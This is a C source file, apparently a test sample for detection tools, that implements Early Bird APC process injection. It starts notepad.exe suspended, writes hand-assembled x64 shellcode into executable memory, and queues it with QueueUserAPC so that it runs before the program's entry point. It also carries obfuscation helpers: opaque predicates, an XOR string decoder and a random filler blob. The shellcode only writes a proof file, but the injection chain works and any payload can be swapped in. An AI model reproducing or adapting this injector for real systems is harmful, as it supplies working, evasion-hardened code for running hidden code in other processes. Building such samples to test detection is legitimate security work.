// SAMPLE: g1_03 | Early Bird APC Injection | Group: Process Injection
//
// Description:
//   Creates a sacrificial process (notepad.exe) in a CREATE_SUSPENDED state,
//   allocates memory and writes machine code payload and parameters via WriteProcessMemory,
//   queues an Asynchronous Procedure Call (APC) to the main suspended thread via QueueUserAPC,
//   and resumes the thread via ResumeThread.
//   As the process initializes, the APC fires during early runtime alertable state,
//   executing the payload before main entrypoint.
//
// C1 Verification Rule:
//   Proof file MUST be written by the APC routine executing inside the target
//   process space before or during process startup. Injector main process does NOT write the proof.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_03_early_bird_apc.exe g1_03_early_bird_apc.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_03_early_bird_apc"
#define TECHNIQUE_NAME "EarlyBirdAPCInjection"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _REMOTE_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnExitThread;       // offset 0x18
    UINT_PTR pProofFilePath;      // offset 0x20
    UINT_PTR pProofString;        // offset 0x28
    DWORD    dwProofStringLen;    // offset 0x30
    DWORD    dwBytesWritten;      // offset 0x34
} REMOTE_PARAMS;

/*
 * Pure x64 machine code routine executed inside target process via QueueUserAPC.
 * For an APC routine, RCX receives the dwData parameter (which points to REMOTE_PARAMS).
 * The routine calls CreateFileA, WriteFile, CloseHandle, and returns cleanly so the thread can continue.
 *
 * Disassembly:
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x20]
 *   mov edx, 0x40000000
 *   xor r8d, r8d
 *   xor r9d, r9d
 *   mov dword ptr [rsp + 0x20], 2
 *   mov dword ptr [rsp + 0x28], 0x80
 *   mov qword ptr [rsp + 0x30], 0
 *   call [rbx]                        ; CreateFileA
 *   cmp rax, -1
 *   je exit_label
 *   mov r12, rax
 *   mov rcx, r12
 *   mov rdx, [rbx + 0x28]
 *   mov r8d, [rbx + 0x30]
 *   lea r9, [rbx + 0x34]
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; WriteFile
 *   mov rcx, r12
 *   call [rbx + 0x10]                 ; CloseHandle
 * exit_label:
 *   add rsp, 0x48
 *   ret                               ; clean APC return to caller
 */
static const unsigned char g_ApcStubX64[] = {
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x1F,                                     // je to exit (+0x1F bytes)
    0x49, 0x89, 0xC4,                               // mov r12, rax (hFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0x48, 0x8B, 0x53, 0x28,                         // mov rdx, [rbx + 0x28] (proofStr)
    0x44, 0x8B, 0x43, 0x30,                         // mov r8d, [rbx + 0x30] (strLen)
    0x4C, 0x8D, 0x4B, 0x34,                         // lea r9, [rbx + 0x34] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    // exit:
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0xC3                                            // ret
};

#ifndef C1_OP_VOLATILE
#define C1_OP_VOLATILE
/* Operator helper: opaque predicates.  Both read a volatile object, so the
   compiler must emit the load and cannot fold the branch away. */
static volatile unsigned int c1_vz = 0u;
static volatile unsigned int c1_vz2 = 0u;
__attribute__((used))
static const unsigned char c1_ro_blob[512] = { 0xf4, 0xc1, 0x7c, 0x30, 0x49, 0x9a, 0x98, 0xd6, 0xca, 0xc4, 0x2d, 0x4a, 0xa2, 0xff, 0xe1, 0x4a, 0x0a, 0x08, 0xd9, 0xe6, 0x2d, 0xc1, 0x2d, 0x76, 0x32, 0xff, 0x27, 0x4f, 0xea, 0x96, 0x28, 0x88, 0x87, 0xfd, 0x5b, 0xcc, 0xc6, 0x52, 0x28, 0xfc, 0x39, 0x83, 0xed, 0xfb, 0x73, 0x8e, 0x57, 0x87, 0xe3, 0x23, 0xd6, 0x4d, 0xa4, 0x6e, 0x6a, 0x19, 0x4e, 0xb8, 0x37, 0x38, 0x1a, 0xfe, 0x6b, 0x42, 0x1c, 0xd8, 0x63, 0xd2, 0x5d, 0x9b, 0x99, 0xec, 0x55, 0xa7, 0x99, 0xc9, 0xe3, 0x0a, 0x1b, 0xe7, 0x94, 0x41, 0x21, 0xd0, 0xe9, 0xda, 0x0e, 0x28, 0xd4, 0xd4, 0xeb, 0x53, 0x5a, 0x02, 0x2e, 0x6f, 0x15, 0x51, 0x81, 0x76, 0x88, 0x14, 0xf6, 0xac, 0x55, 0x3a, 0xb8, 0xbd, 0xb3, 0x9b, 0x69, 0xe3, 0x6c, 0x1c, 0x5f, 0xac, 0x69, 0xab, 0x7e, 0xa0, 0xfa, 0x06, 0x17, 0xcf, 0xcb, 0x10, 0x13, 0x2f, 0x6b, 0x5b, 0x3a, 0x0a, 0x7c, 0x2a, 0x5d, 0x31, 0xa6, 0x5a, 0x92, 0x6d, 0x5c, 0xb7, 0xe2, 0x80, 0x3f, 0x81, 0x2d, 0xd7, 0x12, 0x13, 0x7c, 0x7c, 0xfb, 0x23, 0x60, 0xeb, 0x33, 0xe3, 0x41, 0xbe, 0xcf, 0x51, 0x7d, 0x07, 0x9e, 0xbf, 0xa5, 0x76, 0x5d, 0x2d, 0x80, 0xce, 0xc0, 0xaf, 0x3b, 0x18, 0x00, 0xb9, 0x43, 0x6a, 0x7c, 0x5f, 0x92, 0x5c, 0xb0, 0xd2, 0xd5, 0x3b, 0x26, 0xc4, 0xab, 0x38, 0xa4, 0x19, 0xd7, 0x41, 0x1f, 0xf5, 0x91, 0xba, 0x04, 0xe7, 0x4e, 0x65, 0xfc, 0x4c, 0x2a, 0xf4, 0x7d, 0x0e, 0x4f, 0x63, 0x7b, 0xdb, 0x75, 0xb5, 0xba, 0xe7, 0x63, 0x45, 0x09, 0xc3, 0xca, 0xf9, 0xac, 0x82, 0x8b, 0x92, 0x25, 0x15, 0x30, 0x55, 0x0e, 0x13, 0x7b, 0xfb, 0x95, 0x9e, 0xb2, 0x08, 0xbd, 0xcc, 0xc3, 0x0f, 0x4e, 0x2a, 0x34, 0xab, 0xc9, 0xea, 0xdf, 0xc8, 0x58, 0x21, 0x0a, 0xc0, 0x61, 0xa6, 0x10, 0x00, 0x91, 0x35, 0xc8, 0xb1, 0xac, 0x1b, 0x95, 0x5e, 0x3f, 0x8d, 0xbc, 0x57, 0xe3, 0x78, 0x50, 0x8d, 0xa2, 0x3c, 0xc5, 0xd6, 0x46, 0xa4, 0x5d, 0xe7, 0xbe, 0xd2, 0xcd, 0xe1, 0x1d, 0xe6, 0x31, 0x16, 0xe0, 0xd4, 0xf4, 0x60, 0x99, 0x7f, 0x2e, 0xc0, 0x3c, 0xb6, 0x94, 0xd8, 0x5f, 0x84, 0x9f, 0x9d, 0xa8, 0x7c, 0xa6, 0xdc, 0xdb, 0xb6, 0x66, 0xe6, 0xe6, 0xff, 0xa8, 0xcb, 0x65, 0x90, 0x87, 0x9f, 0x6b, 0xd8, 0xeb, 0x70, 0x6b, 0xef, 0x8d, 0x94, 0x94, 0xac, 0x30, 0x82, 0x84, 0xbd, 0x53, 0x3a, 0xae, 0x13, 0x58, 0x28, 0x60, 0x53, 0x90, 0xad, 0x80, 0xd8, 0x20, 0x76, 0xfd, 0x52, 0x74, 0xcd, 0x62, 0xb6, 0xe4, 0x7f, 0x05, 0x88, 0x1b, 0x5c, 0xf3, 0xba, 0x96, 0x8a, 0xd5, 0xfd, 0x07, 0xaf, 0x4d, 0x8d, 0x3f, 0xa4, 0xaf, 0x14, 0xc4, 0x0e, 0xa8, 0x33, 0x54, 0xb1, 0xc8, 0x57, 0x24, 0x8d, 0x84, 0xab, 0xf0, 0x4f, 0x25, 0xa7, 0x4e, 0xc0, 0xd1, 0x09, 0x54, 0xd3, 0xff, 0x40, 0x9a, 0x46, 0xd3, 0xde, 0x56, 0x8c, 0x8c, 0xcd, 0xd4, 0x34, 0x27, 0x61, 0x21, 0xc0, 0xb8, 0x53, 0x14, 0xc4, 0x82, 0xd7, 0x2f, 0xd0, 0x9b, 0x67, 0x92, 0x68, 0xa2, 0xe3, 0x6c, 0x84, 0x26, 0x60, 0x90, 0x99, 0x84, 0x96, 0x12, 0x25, 0x64, 0xc4, 0x22, 0x3d, 0x4e, 0xef, 0x5e, 0x07, 0x90, 0xfc, 0x93, 0x3c, 0xc0, 0x22, 0xcb, 0x15, 0xf6, 0x20, 0xbe, 0x40, 0xf3, 0x72, 0x64, 0xdd, 0x93, 0x68, 0xe4, 0x4b, 0x09, 0x73, 0xe1, 0xc0, 0xfe, 0x88, 0xf9, 0x00, 0xe4, 0x26, 0x0a, 0xfd, 0x7c, 0x4e, 0x08, 0x78, 0x55, 0xe7, 0x9d, 0x58, 0x59, 0x60, 0xb4, 0x77, 0x83, 0x09, 0xce, 0xa8, 0x4f, 0x33, 0xab, 0x37, 0xae, 0x89, 0xaa, 0x12, 0xe1, 0xce, 0xf6, 0x9b, 0x21, 0x72, 0x3d, 0x94 };
#ifndef C1_OP_DECODE
#define C1_OP_DECODE
/* Operator helper: in-place string decode.
   The buffer is a compound literal owned by the *caller's* block, so this is
   reentrant and thread-safe: no shared state, no allocation. */
static char *c1_dec(unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    return (char *)b;
}
#endif

static __attribute__((noinline)) int c1_opq(void)      { return (int)(c1_vz) + 1; }
static __attribute__((noinline)) int c1_opq_false(void) { return (int)(c1_vz2) - (int)(c1_vz2); }
#endif

static int format_c1_proof_string__impl(const char *sample_id, const char *technique, char *out_buf, size_t buf_size);
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    if (c1_opq()) { return format_c1_proof_string__impl(sample_id, technique, out_buf, buf_size); }
    return format_c1_proof_string__impl(sample_id, technique, out_buf, buf_size);
}

static int format_c1_proof_string__impl(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve kernel32 APIs
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, c1_dec((unsigned char[]){0x9b, 0xea, 0x93, 0xf5, 0x9a, 0x82, 0x83, 0x9d, 0x9d, 0x9b, 0x26, 0x79, 0x7b, 0x3b, 0x4d, 0x4b, 0x44, 0x56, 0x57, 0x2b, 0x6c, 0x38, 0x3f, 0x13, 0x06, 0x0a, 0x1a, 0x4e, 0xb6, 0xa5, 0xf6, 0xf5, 0xcc, 0x87, 0xc6, 0xd4, 0xd2, 0xa7, 0xa6, 0xb4, 0xf6, 0xd5}, 42, 0xc0u));
        return EXIT_FAILURE;
    }

    UINT_PTR pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    UINT_PTR pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    UINT_PTR pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    if (!pfnCreateFileA || !pfnWriteFile || !pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32.\n");
        return EXIT_FAILURE;
    }

    // 2. Launch target process in CREATE_SUSPENDED state
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);

    char targetCmd[] = "notepad.exe";
    if (!CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[-] Failed to spawn target process suspended: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Target process spawned in SUSPENDED state (PID: %lu, handle: %p)\n",
           pi.dwProcessId, pi.hProcess);

    // 3. Allocate RWX buffer in suspended process
    const SIZE_T remoteAllocSize = 4096;
    LPVOID pRemoteBase = VirtualAllocEx(
        pi.hProcess,
        NULL,
        remoteAllocSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pRemoteBase) {
        fprintf(stderr, "[-] VirtualAllocEx failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Allocated remote memory in PID %lu at: 0x%p\n", pi.dwProcessId, pRemoteBase);

    // 4. Construct payload data
    char proofFilePath[] = C1_PROOF_PATH;
    char proofString[512] = {0};
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));

    REMOTE_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = pfnCreateFileA;
    params.pfnWriteFile     = pfnWriteFile;
    params.pfnCloseHandle   = pfnCloseHandle;
    params.pfnExitThread    = 0;
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;

    // 5. Write stub and parameters into suspended target process
    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_STUB,
                       g_ApcStubX64, sizeof(g_ApcStubX64), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PARAMS,
                       &params, sizeof(params), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_FILEPATH,
                       proofFilePath, sizeof(proofFilePath), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PROOFSTR,
                       proofString, (SIZE_T)proofLen, &written);

    printf("[+] Injected APC execution stub and parameters into suspended target.\n");

    // 6. Queue APC to the suspended process main thread
    PAPCFUNC pApcRoutine = (PAPCFUNC)((BYTE *)pRemoteBase + OFFSET_STUB);
    ULONG_PTR apcData = (ULONG_PTR)((BYTE *)pRemoteBase + OFFSET_PARAMS);

    DWORD qResult = QueueUserAPC(pApcRoutine, pi.hThread, apcData);
    if (!qResult) {
        fprintf(stderr, "[-] QueueUserAPC failed: %lu\n", GetLastError());
        VirtualFreeEx(pi.hProcess, pRemoteBase, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Early Bird APC successfully queued to main thread.\n");

    // 7. Resume the main thread to trigger APC delivery
    DWORD prevSuspendCount = ResumeThread(pi.hThread);
    if (prevSuspendCount == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread failed: %lu\n", GetLastError());
        VirtualFreeEx(pi.hProcess, pRemoteBase, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Main thread resumed (prev suspend count: %lu). Waiting for APC delivery...\n",
           prevSuspendCount);

    // 8. Poll for proof file generation
    BOOL verified = FALSE;
    for (int i = 0; i < 50; i++) {
        Sleep(100);
        if (GetFileAttributesA(C1_PROOF_PATH) != INVALID_FILE_ATTRIBUTES) {
            verified = TRUE;
            break;
        }
    }

    // 9. Cleanup
    VirtualFreeEx(pi.hProcess, pRemoteBase, 0, MEM_RELEASE);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    if (!verified) {
        fprintf(stderr, "[-] Proof file %s not found after Early Bird APC execution!\n", C1_PROOF_PATH);
        return EXIT_FAILURE;
    }

    printf("[+] Early Bird APC injection executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
